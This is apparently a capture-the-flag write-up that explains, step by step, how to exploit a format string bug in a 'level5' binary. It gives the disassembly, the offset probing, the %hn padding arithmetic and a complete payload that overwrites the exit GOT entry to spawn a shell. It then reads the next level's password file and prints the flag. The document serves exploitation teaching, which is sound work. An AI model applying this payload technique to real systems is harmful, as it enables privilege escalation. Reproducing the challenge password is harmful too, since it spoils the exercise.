# Intro

This guide describes the process used to exploit a format string vulnerability in the `level5` executable. The vulnerability allows arbitrary memory read and write due to unsafe usage of `printf(buffer)`.

The objective is to overwrite the `exit` entry in the Global Offset Table (GOT) so that it points to the hidden function `o`, which ultimately triggers `system("/bin/sh")`.

# Exploit

The `level5` binary contains a format string vulnerability caused by passing user input directly into `printf`.

Because the format string is fully user-controlled, it is possible to:

- leak stack memory to determine argument layout
- identify the correct stack offset for controlled input
- perform arbitrary memory writes using `%n` / `%hn`

---

# Type of Exploit

## Format String Vulnerability

The vulnerability is caused by an unsafe call to `printf` where the user input is interpreted as the format string:

```c
printf(buffer);
```

Instead of a secure implementation such as:

```c
printf("%s", buffer);
```

This allows attacker-controlled format specifiers to be executed by the program, including:

- `%x` → leak stack values and memory contents
- `%p` → leak pointer addresses
- `%n` / `%hn` → write the number of printed characters into memory

# Step by step

## Step 0 – Execute the Binary with Random Input

The executable should first be tested using arbitrary input in order to observe its behavior.

Example:

```bash
./level5
AAAA.%x.%x.%x.%x.%x.%x
```

The output confirms that format specifiers are being interpreted, indicating a format string vulnerability.

---

## Step 1 – Identify the Format String Vulnerability

Look at disassembly to find Format String Vulnerability.

```bash
objdump -d level5
```

In disassemby of function `<n>` we find:

```bash
 80484dc:	8d 85 f8 fd ff ff    	lea    -0x208(%ebp),%eax
 80484e2:	89 04 24             	mov    %eax,(%esp)
 80484e5:	e8 b6 fe ff ff       	call   80483a0 <fgets@plt>
 80484ea:	8d 85 f8 fd ff ff    	lea    -0x208(%ebp),%eax
 80484f0:	89 04 24             	mov    %eax,(%esp)
 80484f3:	e8 88 fe ff ff       	call   8048380 <printf@plt>
```

The program uses user input directly as the format string in `printf`:

```c
printf(buffer);
```

This allows the attacker to:

- read stack memory using `%x`
- locate argument positions
- write to memory using `%n` / `%hn`

---

## Step 2 – Identify the Binary Structure

### Main Flow

- `main` calls function `n`
- `n` reads user input using `fgets`
- `n` prints the buffer using `printf(buffer)`
- after printing, `n` calls `exit()`

### Hidden Function

```bash
objdump -d level5
```

In disassemby look at function `<o>` we find:

```bash
080484a4 <o>:
 80484a4:	55                   	push   %ebp
 80484a5:	89 e5                	mov    %esp,%ebp
 80484a7:	83 ec 18             	sub    $0x18,%esp
 80484aa:	c7 04 24 f0 85 04 08 	movl   $0x80485f0,(%esp)
 80484b1:	e8 fa fe ff ff       	call   80483b0 <system@plt>
 80484b6:	c7 04 24 01 00 00 00 	movl   $0x1,(%esp)
 80484bd:	e8 ce fe ff ff       	call   8048390 <_exit@plt>
```

There is a hidden function. Which is newer called in normal program execution:

```text
0x080484a4
```

This function calls:

```c
system("/bin/sh");
```

### Objective

Since returning normally from `<n>` is not useful, the exploit hijacks control flow by overwriting the `exit` entry in the GOT. This forces execution to jump to function `<o>` instead of terminating.

---

## Step 3 – Identify Target Address and Value

### Target Function Address

The function to execute is:

```text
0x080484a4
```

### GOT Entry to Overwrite

The `exit` GOT entry is located at:

```text
0x08049838
```

### Stack Offset

The correct stack offset is:

```text
4
```

This was determined through reverse engineering and a leak test such as `AAAA.%x...`.

---

## Step 4 – Determine Stack Offset

Stack offset is determined using format string probing.

Example input:

```bash
./level5
AAAA.%x.%x.%x.%x.%x.%x.%x.%x
```

The output confirms that our input is located at stack position:

```text
4
```

Therefore, the correct offset is:

```text
4
```

---

## Step 5 – Analyze Write Strategy

Directly writing `0x080484a4` in one operation is not practical.

Therefore, the value is split into two 2-byte writes using `%hn`.

### Value Breakdown

| Part | Value | Decimal |
|---|---:|---:|
| Lower half | `0x84a4` | 33956 |
| Upper half | `0x0804` | 2052 |

---

## Step 6 – Address Layout

Two consecutive addresses are used for partial writes:

```text
\x38\x98\x04\x08   (exit GOT entry)
\x3a\x98\x04\x08   (exit GOT entry + 2)
```

These target:

- lower 2 bytes
- upper 2 bytes

of the GOT entry for `exit`.

---

## Step 7 – Calculate Padding

### First Write

To write `0x84a4`:

- the two 4-byte addresses contribute 8 bytes already printed
- required padding is:

```text
33956 - 8 = 33948
```

Format:

```text
%33948c%4$hn
```

This writes the lower half to the 4th stack position.

---

### Second Write

To write `0x0804`, the value must be handled with wraparound because it is smaller than the current count.

We advance to:

```text
0x10804 = 67588
```

Then calculate:

```text
67588 - 33956 = 33632
```

Format:

```text
%33632c%5$hn
```

This writes the upper half to the 5th stack position.

---

## Step 8 – Construct Payload

The payload uses:

| Component | Purpose |
|---|---|
| `\x38\x98\x04\x08` | Address of `exit@GOT` |
| `\x3a\x98\x04\x08` | Address of `exit@GOT + 2` |
| `%33948c` | Padding for first half-write |
| `%4$hn` | Write lower 2 bytes |
| `%33632c` | Padding for second half-write |
| `%5$hn` | Write upper 2 bytes |

Final payload:

```bash
(python -c 'import sys; sys.stdout.write("\x38\x98\x04\x08\x3a\x98\x04\x08%33948c%4$hn%33632c%5$hn")'; cat -) | ./level5
```

---

## Step 9 – Execute Exploit

Run the payload in the terminal:

```bash
(python -c 'import sys; sys.stdout.write("\x38\x98\x04\x08\x3a\x98\x04\x08%33948c%4$hn%33632c%5$hn")'; cat -) | ./level5
```

Because `o` spawns a shell, keep standard input open with `cat -` so interaction continues after the overwrite succeeds.

---

## Step 10 – Retrieve Password

Once privilege escalation is achieved, retrieve the next level password:

```bash
cat /home/user/level6/.pass
```

# Why this works

This exploit abuses a format string vulnerability caused by passing user input directly into `printf()`. Because the attacker controls the format string, special specifiers like `%hn` can write arbitrary values into memory. The exploit overwrites the GOT entry for `exit()` with the address of a hidden function that executes `system("/bin/sh")`. When the program later calls `exit()`, execution is redirected into the shell-spawning function instead of terminating normally.

# Pass

```text
d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31
```
